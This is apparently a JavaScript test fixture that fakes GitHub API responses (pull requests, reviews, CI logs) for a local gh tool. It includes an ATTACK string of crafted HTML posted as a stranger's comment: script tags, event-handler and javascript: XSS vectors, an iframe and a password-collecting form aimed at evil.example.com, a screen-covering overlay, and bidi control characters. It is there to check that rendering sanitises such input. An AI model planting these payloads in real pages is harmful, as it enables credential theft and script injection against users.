// 偽の GitHub の中身と、聞かれたことへの返事（gh.mjs が使う）。人とリポジトリの名前は、どれも架空のもの。
// 返事の形は、公開のリポジトリを本物の gh で読んで確かめたもの（queries/*.graphql の項目）。

const NOW = Date.now();
const before = (minutes) => new Date(NOW - minutes * 60000).toISOString().replace(/\.\d+Z$/, 'Z');
const user = (login) => ({ __typename: 'User', login });
const bot = (login) => ({ __typename: 'Bot', login });
export const REPO = 'example/web-app';

let last = 0;
const id = (kind) => `${kind}_${++last}`;
const run = (name, conclusion, { status = 'COMPLETED', workflow = 'CI', minutes = 20, took = 130, job = 1000 + ++last, event = 'pull_request', title = null } = {}) => ({
  __typename: 'CheckRun',
  id: id('CR'),
  databaseId: job,
  name,
  title,
  status,
  conclusion,
  startedAt: before(minutes),
  completedAt: status === 'COMPLETED' ? new Date(NOW - minutes * 60000 + took * 1000).toISOString().replace(/\.\d+Z$/, 'Z') : null,
  detailsUrl: `https://github.com/${REPO}/actions/runs/500/job/${job}`,
  checkSuite: { id: 'CS_1', app: { name: 'GitHub Actions', slug: 'github-actions' }, workflowRun: { databaseId: 500, event, workflow: { name: workflow } } },
});
const status = (context, state, description) => ({ __typename: 'StatusContext', id: id('SC'), context, state, description, targetUrl: 'https://ci.example.com/build/1', createdAt: before(18) });

/** 細工した本文。どれも動かず、文字も出ない（出てよいのは「安全な文」だけ） */
export const ATTACK = `<p dir="auto">安全な文</p>
<script>document.title = 'stolen'; window.stolen = true;</script>
<img src="x" onerror="window.stolen = true"><img src="https://camo.githubusercontent.com/none/1" onload="window.stolen = true" alt="読めない画像">
<a href="javascript:window.stolen=true">押しても動かない</a>
<iframe src="https://evil.example.com/"></iframe><style>body { display: none }</style>
<form action="https://evil.example.com/"><input name="password"><button>送る</button></form>
<div style="position: fixed; inset: 0; background: red" onclick="window.stolen = true" class="menu">重ねた文</div>
<svg><script>window.stolen = true</script></svg><details ontoggle="window.stolen = true" open=""><summary>開く</summary>中身</details>
<p>右から左\u202Eの文字\u200B</p>`;

const BODY = `<h3 dir="auto">概要</h3>
<p dir="auto">ログインした後、開いていたページに戻るようにします。<a class="user-mention notranslate" data-hovercard-type="user" href="https://github.com/example-haru">@example-haru</a> さん、確認をお願いします。</p>
<ul class="contains-task-list">
<li class="task-list-item"><input type="checkbox" id="" disabled="" class="task-list-item-checkbox" checked=""> 戻り先を覚える</li>
<li class="task-list-item"><input type="checkbox" id="" disabled="" class="task-list-item-checkbox"> 期限切れの確認</li>
</ul>
<div class="highlight highlight-source-ts notranslate" dir="auto"><pre class="notranslate"><span class="pl-k">const</span> <span class="pl-s1">next</span> <span class="pl-c1">=</span> <span class="pl-en">safe</span>(<span class="pl-s1">query</span>.<span class="pl-c1">next</span>) <span class="pl-c1">??</span> <span class="pl-s">'/'</span><span class="pl-kos">;</span></pre></div>
<markdown-accessiblity-table><table role="table"><thead><tr><th>開いていたページ</th><th align="right">戻り先</th></tr></thead><tbody><tr><td><code class="notranslate">/cart</code></td><td align="right"><code class="notranslate">/cart</code></td></tr><tr><td>なし</td><td align="right"><code class="notranslate">/</code></td></tr></tbody></table></markdown-accessiblity-table>
<p dir="auto">関連: <a class="issue-link js-issue-link" href="https://github.com/${REPO}/issues/7">#7</a></p>`;

const comment = (author, minutes, bodyHTML, more = {}) => ({ __typename: 'IssueComment', id: id('IC'), url: `https://github.com/${REPO}/pull/12#issuecomment-${last}`, author, createdAt: before(minutes), lastEditedAt: null, bodyHTML, isMinimized: false, ...more });
const review = (author, minutes, state, bodyHTML = '') => ({ __typename: 'PullRequestReview', id: id('PRR'), url: `https://github.com/${REPO}/pull/12#pullrequestreview-${last}`, author, state, submittedAt: before(minutes), createdAt: before(minutes), lastEditedAt: null, bodyHTML });
const commit = (minutes, messageHeadline) => {
  const oid = String(++last).padStart(40, 'a');
  return { __typename: 'PullRequestCommit', id: `PRC_${last}`, commit: { oid, abbreviatedOid: oid.slice(-7), messageHeadline, committedDate: before(minutes), url: `https://github.com/${REPO}/commit/${oid}`, author: { name: 'Aoi', user: { login: 'example-aoi' } } } };
};
const HUNK = `@@ -8,6 +8,9 @@ export async function login(query: Query) {\n   const user = await check(query);\n   if (!user) return deny();\n-  return redirect('/');\n+  const next = query.next;\n+  return redirect(next ?? '/');`;
const thread = (reviewId, path, line, comments, more = {}) => ({
  id: id('PRRT'),
  isResolved: false,
  isOutdated: false,
  path,
  line,
  startLine: null,
  originalLine: line,
  diffSide: 'RIGHT',
  subjectType: 'LINE',
  comments: { totalCount: comments.length, nodes: comments.map(([author, minutes, bodyHTML]) => ({ id: id('PRRC'), url: `https://github.com/${REPO}/pull/12#discussion_r${last}`, author, createdAt: before(minutes), lastEditedAt: null, bodyHTML, diffHunk: HUNK, isMinimized: false, state: 'SUBMITTED', pullRequestReview: { id: reviewId } })) },
  ...more,
});

const pull = (number, title, more = {}) => ({
  __typename: 'PullRequest',
  id: `PR_${number}`,
  number,
  title,
  url: `https://github.com/${REPO}/pull/${number}`,
  state: 'OPEN',
  isDraft: false,
  author: user('example-aoi'),
  repository: { nameWithOwner: REPO },
  headRefName: `fix/${number}`,
  headRefOid: String(number).padStart(40, 'b'),
  headRepository: { nameWithOwner: REPO },
  headRepositoryOwner: { login: 'example' },
  isCrossRepository: false,
  baseRefName: 'main',
  additions: 42,
  deletions: 7,
  changedFiles: 3,
  createdAt: before(60 * 24 * 2),
  updatedAt: before(12),
  mergedAt: null,
  closedAt: null,
  mergeable: 'MERGEABLE',
  mergeStateStatus: 'CLEAN',
  reviewDecision: null,
  isInMergeQueue: false,
  autoMergeRequest: null,
  totalCommentsCount: 0,
  labels: { nodes: [] },
  reviewRequests: { nodes: [] },
  latestOpinionatedReviews: { nodes: [] },
  statusCheckRollup: null,
  bodyHTML: '',
  timelineItems: { totalCount: 0, pageInfo: { hasPreviousPage: false, startCursor: null }, nodes: [] },
  reviewThreads: { totalCount: 0, nodes: [] },
  ...more,
});
const issue = (number, title, more = {}) => ({
  __typename: 'Issue',
  id: `I_${number}`,
  number,
  title,
  url: `https://github.com/${REPO}/issues/${number}`,
  state: 'OPEN',
  stateReason: null,
  author: user('example-haru'),
  repository: { nameWithOwner: REPO },
  createdAt: before(60 * 24 * 5),
  updatedAt: before(200),
  closedAt: null,
  comments: { totalCount: 0 },
  labels: { nodes: [] },
  assignees: { nodes: [] },
  issueDependenciesSummary: { blockedBy: 0 },
  bodyHTML: '',
  milestone: null,
  closedByPullRequestsReferences: { nodes: [] },
  timelineItems: { totalCount: 0, pageInfo: { hasPreviousPage: false, startCursor: null }, nodes: [] },
  ...more,
});
const rollup = (state, nodes) => ({ state, contexts: { totalCount: nodes.length, nodes } });

/** 初めにあるもの。#12 は、CI が落ちて、変更を頼まれている PR。ブランチは fix/login */
export function first() {
  last = 0;
  const [asked, approved] = [review(user('example-haru'), 90, 'CHANGES_REQUESTED', '<p dir="auto">外のサイトに飛べてしまいそうです。</p>'), review(user('example-mio'), 40, 'APPROVED', '')];
  const talk = [
    commit(60 * 47, 'ログインの後に、開いていたページへ戻す'),
    { __typename: 'ReviewRequestedEvent', id: id('EV'), actor: { login: 'example-aoi' }, createdAt: before(60 * 46), requestedReviewer: user('example-haru') },
    comment(bot('example-coverage'), 60 * 45, '<p dir="auto">カバレッジ: <strong>84.2%</strong>（+0.3%）</p>'),
    asked,
    commit(70, '戻り先を確かめる'),
    commit(65, '試験を足す'),
    comment(user('example-aoi'), 60, '<p dir="auto">直しました。もう一度見てください。</p>', { lastEditedAt: before(58) }),
    comment(user('example-stranger'), 50, ATTACK),
    approved,
    { __typename: 'CrossReferencedEvent', id: id('EV'), actor: { login: 'example-haru' }, createdAt: before(30), source: { __typename: 'Issue', number: 7, title: 'ログインすると、いつもトップページに戻る', url: `https://github.com/${REPO}/issues/7`, repository: { nameWithOwner: REPO } } },
  ];
  const threads = [
    thread(asked.id, 'src/login.ts', 12, [
      [user('example-haru'), 90, '<p dir="auto"><code class="notranslate">next</code> に外の URL を渡せます。同じサイトの中だけにしてください。</p>'],
      [user('example-aoi'), 66, '<p dir="auto">確かめる関数を足しました。</p>'],
    ]),
    thread(asked.id, 'src/safe.ts', 3, [[user('example-haru'), 89, '<p dir="auto">この名前は、もう少し具体的にしたいです。</p>']], { isResolved: true }),
  ];
  const checks = [
    run('test (ubuntu)', 'FAILURE', { job: 9001 }),
    run('lint', 'SUCCESS'),
    run('build', null, { status: 'IN_PROGRESS', minutes: 3 }),
    run('test (macos)', 'SUCCESS'),
    run('e2e', 'SKIPPED'),
    run('types', 'SUCCESS'),
    status('deploy/preview', 'SUCCESS', 'プレビューの用意ができました'),
  ];
  return {
    viewer: 'example-aoi',
    permission: 'WRITE',
    pulls: [
      pull(12, 'ログインの後に、開いていたページへ戻す', {
        headRefName: 'fix/login',
        reviewDecision: 'CHANGES_REQUESTED',
        mergeStateStatus: 'BLOCKED',
        totalCommentsCount: 6,
        labels: { nodes: [{ name: 'bug', color: 'd73a4a' }, { name: '画面', color: '0e8a16' }] },
        latestOpinionatedReviews: { nodes: [{ state: 'CHANGES_REQUESTED', author: user('example-haru') }, { state: 'APPROVED', author: user('example-mio') }] },
        reviewRequests: { nodes: [{ requestedReviewer: { __typename: 'Team', slug: 'web-team' } }] },
        statusCheckRollup: rollup('FAILURE', checks),
        bodyHTML: BODY,
        timelineItems: { totalCount: talk.length, pageInfo: { hasPreviousPage: false, startCursor: null }, nodes: talk },
        reviewThreads: { totalCount: threads.length, nodes: threads },
      }),
      pull(11, '一覧の読み込みを速くする', { author: user('example-mio'), reviewDecision: 'APPROVED', additions: 210, deletions: 88, changedFiles: 9, updatedAt: before(95), totalCommentsCount: 2, statusCheckRollup: rollup('SUCCESS', [run('lint', 'SUCCESS'), run('test', 'SUCCESS')]) }),
      pull(10, '設定の画面に、とても長い題を付けたときに、折り返して最後まで読めるかを確かめるための PR', { isDraft: true, mergeStateStatus: 'DRAFT', updatedAt: before(60 * 26) }),
      pull(9, '依存を更新する', { author: bot('example-updates'), state: 'MERGED', mergedAt: before(60 * 24 * 3), updatedAt: before(60 * 24 * 3), labels: { nodes: [{ name: 'dependencies', color: '0366d6' }] } }),
    ],
    issues: [
      issue(7, 'ログインすると、いつもトップページに戻る', {
        comments: { totalCount: 1 },
        labels: { nodes: [{ name: 'bug', color: 'd73a4a' }] },
        assignees: { nodes: [{ login: 'example-aoi' }] },
        bodyHTML: '<p dir="auto">カートを開いてからログインすると、カートではなくトップページが開きます。</p>',
        closedByPullRequestsReferences: { nodes: [{ number: 12, title: 'ログインの後に、開いていたページへ戻す', url: `https://github.com/${REPO}/pull/12`, state: 'OPEN', isDraft: false, repository: { nameWithOwner: REPO } }] },
        timelineItems: { totalCount: 2, pageInfo: { hasPreviousPage: false, startCursor: null }, nodes: [{ __typename: 'LabeledEvent', id: id('EV'), actor: { login: 'example-haru' }, createdAt: before(60 * 24 * 5), label: { name: 'bug', color: 'd73a4a' } }, comment(user('example-mio'), 300, '<p dir="auto">私のところでも起きます。</p>')] },
      }),
      issue(5, 'ダークモードで、入力欄の枠が見えない', { labels: { nodes: [{ name: '画面', color: '0e8a16' }] }, issueDependenciesSummary: { blockedBy: 1 }, updatedAt: before(60 * 24 * 4) }),
    ],
    branches: ['main', 'fix/login', 'fix/11', 'fix/10'],
    template: null,
  };
}

/** 落ちたジョブの記録。落ちたステップの前と後の行は、出さない。時刻は、聞かれるたびにずれないように、決めておく */
const minute = (value) => `2031-01-03T00:${value}:00Z`;
const STEP = [minute(20), minute(21)];
const LOG = [
  [minute(18), '##[group]Run actions/checkout@v4'],
  [minute(18), '前のステップの行'],
  [STEP[0], '##[group]Run npm test'],
  [STEP[0], '\x1b[36;1mnpm test\x1b[0m'],
  [STEP[0], '##[endgroup]'],
  [STEP[0], '✔ カートへ戻る (12ms)'],
  [STEP[1], '\x1b[31m✖ 外のサイトには戻らない (3ms)\x1b[39m'],
  [STEP[1], '##[error]AssertionError: "https://evil.example.com" !== "/"'],
  [STEP[1], '##[error]Process completed with exit code 1.'],
  [STEP[1], '##[warning]片付けの行'],
  [minute(23), '後のステップの行'],
];

const place = (state) => ({ id: 'R_1', nameWithOwner: REPO, url: `https://github.com/${REPO}`, viewerPermission: state.permission, defaultBranchRef: { name: 'main' }, mergeCommitAllowed: true, squashMergeAllowed: true, rebaseMergeAllowed: false, autoMergeAllowed: true, viewerDefaultMergeMethod: 'SQUASH', deleteBranchOnMerge: false });
const gone = (what) => ({ error: ['NOT_FOUND', `Could not resolve to ${what}.`] });

/** 検索。使う言葉だけを見る */
function search(state, words) {
  const all = words.includes('is:issue') ? state.issues : state.pulls;
  const me = words.includes('author:@me') ? ({ author }) => author.login === state.viewer : words.includes('assignee:@me') ? ({ assignees }) => assignees.nodes.some(({ login }) => login === state.viewer) : () => true;
  const open = words.includes('is:open') ? ({ state }) => state === 'OPEN' : words.includes('is:closed') ? ({ state }) => state !== 'OPEN' : () => true;
  const typed = words.replace(/\([^)]*\)/, '').split(/\s+/).filter((word) => word && !word.includes(':'));
  return all.filter((one) => me(one) && open(one) && typed.every((word) => one.title.includes(word)));
}
/** 一覧では、チェックは数だけを返す */
const counted = (one) => {
  if (!one.statusCheckRollup) return one;
  const count = (kind, name) => {
    const found = {};
    for (const node of one.statusCheckRollup.contexts.nodes.filter(({ __typename }) => __typename === kind)) found[name(node)] = (found[name(node)] ?? 0) + 1;
    return Object.entries(found).map(([state, count]) => ({ state, count }));
  };
  return { ...one, statusCheckRollup: { state: one.statusCheckRollup.state, contexts: { checkRunCountsByState: count('CheckRun', (node) => node.conclusion ?? node.status), statusContextCountsByState: count('StatusContext', (node) => node.state) } } };
};

/** 書き込み。state を変え、返すものを返す */
const WRITES = {
  createPullRequest(state, { title, body, headRefName, baseRefName, draft }) {
    if (state.refuse) return { error: ['UNPROCESSABLE', state.refuse] };
    const number = Math.max(...state.pulls.map((one) => one.number), ...state.issues.map((one) => one.number)) + 1;
    state.pulls.unshift(pull(number, title, { headRefName, baseRefName, isDraft: draft, mergeStateStatus: draft ? 'DRAFT' : 'CLEAN', author: user(state.viewer), createdAt: before(0), updatedAt: before(0), bodyHTML: `<p>${body}</p>` }));
    return { pullRequest: { number, url: `https://github.com/${REPO}/pull/${number}` } };
  },
};

/** 聞かれたことへの返事。{ content } か { error: [種類, 文] }。escape は、色の制御文字が入っているか */
export function answer(state, { args, query = '', variables = {} }) {
  const path = args.find((word) => word.startsWith('repos/'));
  if (path?.endsWith('/logs')) return { escape: true, content: `\ufeff${LOG.map(([at, line]) => `${at.replace('Z', '.1234567Z')} ${line}`).join('\n')}\n` };
  if (path?.includes('/actions/jobs/')) return { content: { steps: [{ name: 'Checkout', conclusion: 'success', started_at: minute(18), completed_at: minute(19) }, { name: 'npm test', conclusion: 'failure', started_at: STEP[0], completed_at: STEP[1] }, { name: 'Upload', conclusion: 'skipped', started_at: minute(23), completed_at: minute(23) }] } };
  if (args.at(-1) !== '-') return { status: 404, content: { message: 'Not Found' } };

  const [, write] = /^\s*mutation[^{]*\{\s*(\w+)/.exec(query) ?? [];
  if (write) {
    const said = WRITES[write]?.(state, variables.input) ?? { error: ['UNPROCESSABLE', `unknown: ${write}`] };
    return said.error ? said : { content: { data: { [write]: said } } };
  }
  const viewer = { login: state.viewer };
  if (query.includes('search(')) {
    const nodes = search(state, variables.words).map(counted);
    return { content: { data: { viewer, search: { issueCount: nodes.length, pageInfo: { hasNextPage: false, endCursor: null }, nodes } } } };
  }
  if (`${variables.owner}/${variables.name}` !== REPO) return gone(`a Repository with the name '${variables.owner}/${variables.name}'`);
  const known = { ...place(state) };
  if (query.includes('pullRequests(headRefName')) {
    const nodes = state.pulls.filter(({ headRefName }) => headRefName === variables.branch);
    return { content: { data: { viewer, repository: { ...known, pullRequests: { nodes }, ...(variables.known && { pullRequest: state.pulls.find(({ number }) => number === variables.pull) ?? null }) } } } };
  }
  if (query.includes('pullRequestTemplates')) return { content: { data: { repository: { pullRequestTemplates: state.template ? [{ filename: 'PULL_REQUEST_TEMPLATE.md', body: state.template }] : [], refs: { nodes: state.branches.map((name) => ({ name, associatedPullRequests: { nodes: state.pulls.filter((one) => one.headRefName === name && one.state === 'OPEN').map(({ number, title }) => ({ number, title })) } })) } } } } };
  if (query.includes('issueOrPullRequest(')) {
    const found = [...state.pulls, ...state.issues].find(({ number }) => number === variables.number);
    return found ? { content: { data: { repository: { issueOrPullRequest: { __typename: found.__typename } } } } } : gone(`an issue or pull request with the number of ${variables.number}`);
  }
  if (query.includes('pullRequest(number')) {
    const found = state.pulls.find(({ number }) => number === variables.number);
    return found ? { content: { data: { viewer, repository: { ...known, pullRequest: found } } } } : gone(`a PullRequest with the number of ${variables.number}`);
  }
  if (query.includes('issue(number')) {
    const found = state.issues.find(({ number }) => number === variables.number);
    return found ? { content: { data: { viewer, repository: { id: 'R_1', viewerPermission: state.permission, issue: found } } } } : gone(`an Issue with the number of ${variables.number}`);
  }
  return { error: ['UNPROCESSABLE', 'the fake gh does not know this query'] };
}
